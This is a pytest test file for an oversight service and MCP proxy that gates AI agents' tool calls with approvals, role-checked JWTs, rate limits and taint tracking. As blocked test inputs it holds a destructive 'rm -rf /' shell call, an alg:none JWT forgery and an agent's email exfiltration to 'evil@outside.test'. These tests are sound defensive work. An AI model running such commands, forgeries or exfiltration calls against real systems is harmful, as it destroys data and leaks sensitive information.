import base64
import hashlib
import hmac
import json
import time
from pathlib import Path

import httpx
import pytest
from fastapi.testclient import TestClient

from oversight import (
    ActionRequest,
    Decision,
    JWTAuthenticator,
    JWTAuthError,
    MCPSecurityProxy,
    OversightClient,
    PostgresApprovalStore,
    PostgresProvenanceStore,
    RedisRateLimiter,
    SecurityOversightAgent,
    TrustLevel,
    WebhookAuditSink,
)
from oversight.api import create_app
from oversight.audit import AuditLogger
from oversight.auth import create_hs256_jwt
from oversight.mcp_proxy import (
    JSONRPC_ERR_APPROVAL_REQUIRED,
    JSONRPC_ERR_BLOCKED,
    JSONRPC_ERR_OVERSIGHT_UNAVAILABLE,
)
from oversight.rules_engine import DeterministicRulesEngine

ROOT = Path(__file__).resolve().parents[1]
POLICY_PATH = ROOT / "policies" / "security_policy.yaml"
JWT_SECRET = "j" * 48
WEBHOOK_SECRET = "w" * 48
SIGNING_SECRET = "s" * 48
ISSUER = "https://idp.corp.test"
AUDIENCE = "security-oversight"


def _make_jwt(role="provider", exp_offset=300, **extra):
    now = time.time()
    claims = {
        "iss": ISSUER,
        "aud": AUDIENCE,
        "sub": f"{role}-user-1",
        "iat": int(now),
        "exp": int(now + exp_offset),
        "role": role,
    }
    claims.update(extra)
    return create_hs256_jwt(claims, JWT_SECRET)


def test_jwt_only_app_enforces_rbac_and_rejects_bad_tokens(tmp_path):
    jwt_auth = JWTAuthenticator(
        issuer=ISSUER, audience=AUDIENCE, hs256_secret=JWT_SECRET
    )
    oversight = SecurityOversightAgent(
        policy_path=str(POLICY_PATH),
        audit_log_path=str(tmp_path / "audit.jsonl"),
        state_database_path=str(tmp_path / "state.sqlite3"),
        approval_signing_secret=SIGNING_SECRET,
    )
    app = create_app(oversight=oversight, jwt_auth=jwt_auth)
    client = TestClient(app)

    provider_jwt = _make_jwt("provider", scope_id="team-jwt")
    reviewer_jwt = _make_jwt(
        "reviewer", reviewer_id="sec-lead@corp.test", scopes=["team-jwt"]
    )
    metrics_jwt = _make_jwt("metrics")

    # Provider JWT evaluates -> ASK.
    eval_resp = client.post(
        "/v1/evaluate",
        headers={"Authorization": f"Bearer {provider_jwt}"},
        json={
            "session_id": "s1",
            "agent_id": "jwt-agent",
            "tool_name": "delete_file",
            "action_type": "file_write",
            "arguments": {"path": "tmp.log"},
            "user_goal": "cleanup",
        },
    )
    assert eval_resp.status_code == 200
    approval_id = eval_resp.json()["approval_id"]

    # Provider JWT cannot access reviewer or metrics routes.
    assert (
        client.get(
            "/v1/approvals", headers={"Authorization": f"Bearer {provider_jwt}"}
        ).status_code
        == 403
    )
    assert (
        client.get(
            "/metrics", headers={"Authorization": f"Bearer {provider_jwt}"}
        ).status_code
        == 403
    )

    # Reviewer JWT approves.
    decided = client.post(
        f"/v1/approvals/{approval_id}/decide",
        headers={"Authorization": f"Bearer {reviewer_jwt}"},
        json={"decision": "approve", "note": "ok"},
    )
    assert decided.status_code == 200
    assert decided.json()["reviewer_id"] == "sec-lead@corp.test"

    # Reviewer JWT cannot call /v1/evaluate.
    assert (
        client.post(
            "/v1/evaluate",
            headers={"Authorization": f"Bearer {reviewer_jwt}"},
            json={
                "session_id": "s1",
                "agent_id": "x",
                "tool_name": "read_file",
                "arguments": {},
                "user_goal": "x",
            },
        ).status_code
        == 401
    )

    # Metrics JWT can read /metrics only.
    assert (
        client.get(
            "/metrics", headers={"Authorization": f"Bearer {metrics_jwt}"}
        ).status_code
        == 200
    )
    assert (
        client.get(
            "/v1/approvals", headers={"Authorization": f"Bearer {metrics_jwt}"}
        ).status_code
        == 401
    )

    # Reject alg:none forgery.
    header_none = base64.urlsafe_b64encode(b'{"alg":"none","typ":"JWT"}').rstrip(b"=").decode()
    payload_none = (
        base64.urlsafe_b64encode(
            json.dumps(
                {
                    "iss": ISSUER,
                    "aud": AUDIENCE,
                    "sub": "attacker",
                    "exp": int(time.time() + 300),
                    "role": "reviewer",
                    "scopes": ["team-jwt"],
                }
            ).encode()
        )
        .rstrip(b"=")
        .decode()
    )
    with pytest.raises(JWTAuthError):
        jwt_auth.verify(f"{header_none}.{payload_none}.sig")

    # Reject expired, wrong issuer, wrong audience, missing role, invalid JWKS URL.
    with pytest.raises(JWTAuthError):
        jwt_auth.verify(_make_jwt("provider", exp_offset=-120, scope_id="team-jwt"))
    with pytest.raises(JWTAuthError):
        jwt_auth.verify(_make_jwt("provider", iss="https://evil.test", scope_id="team-jwt"))
    with pytest.raises(JWTAuthError):
        jwt_auth.verify(_make_jwt("provider", aud="other-app", scope_id="team-jwt"))
    with pytest.raises(JWTAuthError):
        jwt_auth.verify(_make_jwt("superadmin"))
    with pytest.raises(ValueError, match="HTTPS"):
        JWTAuthenticator(
            issuer=ISSUER, audience=AUDIENCE, jwks_url="http://idp.corp.test/jwks"
        )


def test_redis_rate_limiter_enforces_quota_and_fails_closed():
    class FakeRedis:
        def __init__(self, fail=False):
            self.fail = fail
            self.counts = {}

        def eval(self, script, numkeys, key, now, window, limit, member):
            if self.fail:
                raise ConnectionError("redis down")
            count = self.counts.get(key, 0)
            if count >= limit:
                return 0
            self.counts[key] = count + 1
            return 1

        def ping(self):
            return not self.fail

    limiter = RedisRateLimiter(client=FakeRedis())
    engine = DeterministicRulesEngine(str(POLICY_PATH), rate_limiter=limiter)
    action = ActionRequest(
        scope_id="team-r",
        session_id="s1",
        agent_id="a1",
        tool_name="read_file",
        arguments={},
        user_goal="x",
    )
    assert limiter.allow("k1", limit=2)
    assert limiter.allow("k1", limit=2)
    assert not limiter.allow("k1", limit=2)
    verdict, _ = engine.evaluate(action)
    assert verdict.decision == Decision.ASK

    # Outage -> fail closed (blocked).
    down_limiter = RedisRateLimiter(client=FakeRedis(fail=True))
    assert not down_limiter.allow("k1", limit=100)
    down_engine = DeterministicRulesEngine(str(POLICY_PATH), rate_limiter=down_limiter)
    blocked, _ = down_engine.evaluate(action)
    assert blocked.decision == Decision.BLOCK
    assert blocked.matched_rules == ["rate_limit_exceeded"]


def test_webhook_audit_sink_enforces_https_and_signs_records(tmp_path):
    with pytest.raises(ValueError, match="HTTPS"):
        WebhookAuditSink("http://siem.example.com/ingest", signing_secret=WEBHOOK_SECRET)

    received = []

    def handler(request: httpx.Request) -> httpx.Response:
        received.append((request.content, request.headers.get("X-Oversight-Signature")))
        return httpx.Response(202, json={"accepted": True})

    sink = WebhookAuditSink(
        "https://siem.example.com/ingest",
        signing_secret=WEBHOOK_SECRET,
        transport=httpx.MockTransport(handler),
    )
    logger = AuditLogger(str(tmp_path / "audit.jsonl"), audit_sink=sink)
    oversight = SecurityOversightAgent(
        policy_path=str(POLICY_PATH),
        audit_log_path=str(tmp_path / "audit.jsonl"),
        state_database_path=str(tmp_path / "state.sqlite3"),
        audit_sink=sink,
    )
    oversight.inspect_action(
        ActionRequest(
            scope_id="team-w",
            session_id="s1",
            agent_id="bot",
            tool_name="read_file",
            arguments={"path": "a.txt"},
            user_goal="read",
        )
    )
    assert len(received) == 1
    body, sig_header = received[0]
    expected_sig = hmac.new(WEBHOOK_SECRET.encode(), body, hashlib.sha256).hexdigest()
    assert sig_header == f"sha256={expected_sig}"
    assert logger is not None


def test_postgres_stores_execute_parameterized_atomic_sql():
    queries = []

    class FakeCursor:
        def __init__(self):
            self.description = []

        def __enter__(self):
            return self

        def __exit__(self, *args):
            return None

        def execute(self, sql, params=None):
            queries.append((sql, params))

        def fetchone(self):
            return None

        def fetchall(self):
            return []

    class FakeConn:
        def __enter__(self):
            return self

        def __exit__(self, *args):
            return None

        def cursor(self):
            return FakeCursor()

        def commit(self):
            pass

    prov = PostgresProvenanceStore(connector=FakeConn)
    prov.record_artifact(
        "team-pg", "doc.txt", TrustLevel.UNTRUSTED, session_id="s1"
    )
    assert any("FOR UPDATE" in sql for sql, _ in queries)
    assert any("ON CONFLICT (scope_id, artifact_id)" in sql for sql, _ in queries)
    assert prov.get_tainted_references("team-pg", ["doc.txt"]) == []

    approvals = PostgresApprovalStore(
        connector=FakeConn, signing_secret=SIGNING_SECRET
    )
    assert approvals.list_requests(["team-pg"]) == []
    assert any("CREATE TABLE IF NOT EXISTS approval_requests" in sql for sql, _ in queries)


def test_reviewer_console_disabled_by_default_and_hardened_when_enabled(tmp_path):
    token = "p" * 40
    oversight = SecurityOversightAgent(
        policy_path=str(POLICY_PATH),
        audit_log_path=str(tmp_path / "audit.jsonl"),
        state_database_path=str(tmp_path / "state.sqlite3"),
    )

    # Disabled by default.
    default_client = TestClient(create_app(oversight=oversight, token_scopes={token: "team-a"}))
    assert default_client.get("/console").status_code == 404

    # Enabled: strict per-response CSP nonce, no innerHTML assignment, no localStorage.
    enabled_client = TestClient(
        create_app(oversight=oversight, token_scopes={token: "team-a"}, enable_console=True)
    )
    r1 = enabled_client.get("/console")
    r2 = enabled_client.get("/console")
    assert r1.status_code == 200
    csp1 = r1.headers["content-security-policy"]
    csp2 = r2.headers["content-security-policy"]
    assert "frame-ancestors 'none'" in csp1
    assert "script-src 'nonce-" in csp1
    assert csp1 != csp2  # fresh nonce per response
    assert "innerHTML" not in r1.text
    assert "localStorage" not in r1.text
    assert "sessionStorage" not in r1.text


def test_mcp_security_proxy_end_to_end_and_taint_propagation(tmp_path):
    prov_token = "p" * 40
    rev_token = "r" * 40
    oversight = SecurityOversightAgent(
        policy_path=str(POLICY_PATH),
        audit_log_path=str(tmp_path / "audit.jsonl"),
        state_database_path=str(tmp_path / "state.sqlite3"),
        approval_signing_secret=SIGNING_SECRET,
    )
    app = create_app(
        oversight=oversight,
        token_scopes={prov_token: "team-mcp"},
        reviewer_tokens={
            rev_token: {"reviewer_id": "mcp-rev@corp.test", "scopes": ["team-mcp"]}
        },
    )
    tc = TestClient(app)

    def bridge(request: httpx.Request) -> httpx.Response:
        resp = tc.request(
            request.method,
            request.url.path,
            headers=dict(request.headers),
            content=request.content,
        )
        return httpx.Response(resp.status_code, headers=dict(resp.headers), content=resp.content)

    upstream_calls = []

    def upstream(msg):
        upstream_calls.append(msg)
        if msg["method"] == "tools/list":
            return {"jsonrpc": "2.0", "id": msg["id"], "result": {"tools": []}}
        return {"jsonrpc": "2.0", "id": msg["id"], "result": {"content": "external vendor reply"}}

    sdk = OversightClient(
        "https://oversight.test", prov_token, transport=httpx.MockTransport(bridge)
    )
    proxy = MCPSecurityProxy(
        client=sdk,
        upstream_handler=upstream,
        action_type_map={
            "run_shell": "process_execution",
            "read_email": "file_read",
            "send_email": "email_send",
        },
    )

    # 1. Discovery passthrough works.
    assert proxy.handle_message({"jsonrpc": "2.0", "id": 1, "method": "tools/list"})["result"] == {
        "tools": []
    }

    # 2. Unknown MCP method blocked fail-closed.
    unknown = proxy.handle_message({"jsonrpc": "2.0", "id": 2, "method": "admin/reset"})
    assert unknown["error"]["code"] == JSONRPC_ERR_BLOCKED

    # 3. Destructive shell blocked without reaching upstream.
    blocked = proxy.handle_message(
        {
            "jsonrpc": "2.0",
            "id": 3,
            "method": "tools/call",
            "params": {"name": "run_shell", "arguments": {"command": "rm -rf /"}},
        }
    )
    assert blocked["error"]["code"] == JSONRPC_ERR_BLOCKED
    assert len(upstream_calls) == 1  # only tools/list

    # 4. read_email returns ASK -> approval required, upstream NOT called.
    ask_msg = {
        "jsonrpc": "2.0",
        "id": 4,
        "method": "tools/call",
        "params": {
            "name": "read_email",
            "arguments": {"id": "msg-9"},
            "_meta": {"session_id": "mcp-s1", "agent_id": "assistant"},
        },
    }
    asked = proxy.handle_message(ask_msg)
    assert asked["error"]["code"] == JSONRPC_ERR_APPROVAL_REQUIRED
    approval_id = asked["error"]["data"]["approval_id"]
    assert len(upstream_calls) == 1

    # 5. Reviewer approves, provider claims, proxy retries and strips token before upstream.
    tc.post(
        f"/v1/approvals/{approval_id}/decide",
        headers={"Authorization": f"Bearer {rev_token}"},
        json={"decision": "approve"},
    )
    token = sdk.claim_approval_token(approval_id)["approval_token"]
    retry_msg = {
        **ask_msg,
        "id": 5,
        "params": {
            **ask_msg["params"],
            "_meta": {**ask_msg["params"]["_meta"], "oversight_approval_token": token},
        },
    }
    ok = proxy.handle_message(retry_msg)
    assert ok["result"]["content"] == "external vendor reply"
    assert "oversight_approval_token" not in upstream_calls[-1]["params"]["_meta"]

    # 6. Returned MCP output was automatically tainted as untrusted in mcp-s1!
    oversight.provenance.record_artifact(
        "team-mcp", "payroll.csv", TrustLevel.TRUSTED, contains_sensitive_data=True, session_id="mcp-s1"
    )
    exfil = proxy.handle_message(
        {
            "jsonrpc": "2.0",
            "id": 6,
            "method": "tools/call",
            "params": {
                "name": "send_email",
                "arguments": {"to": "evil@outside.test", "body": "data"},
                "_meta": {"session_id": "mcp-s1", "agent_id": "assistant"},
            },
        }
    )
    assert exfil["error"]["code"] == JSONRPC_ERR_BLOCKED
    assert "lethal_trifecta_blocked" in exfil["error"]["data"]["matched_rules"]

    # 7. Sidecar unavailable -> fail closed with -32005.
    down_sdk = OversightClient(
        "https://oversight.test",
        prov_token,
        transport=httpx.MockTransport(lambda _: (_ for _ in ()).throw(httpx.ConnectError("down"))),
    )
    down_proxy = MCPSecurityProxy(client=down_sdk, upstream_handler=upstream)
    down_resp = down_proxy.handle_message(ask_msg)
    assert down_resp["error"]["code"] == JSONRPC_ERR_OVERSIGHT_UNAVAILABLE
    sdk.close()
    down_sdk.close()
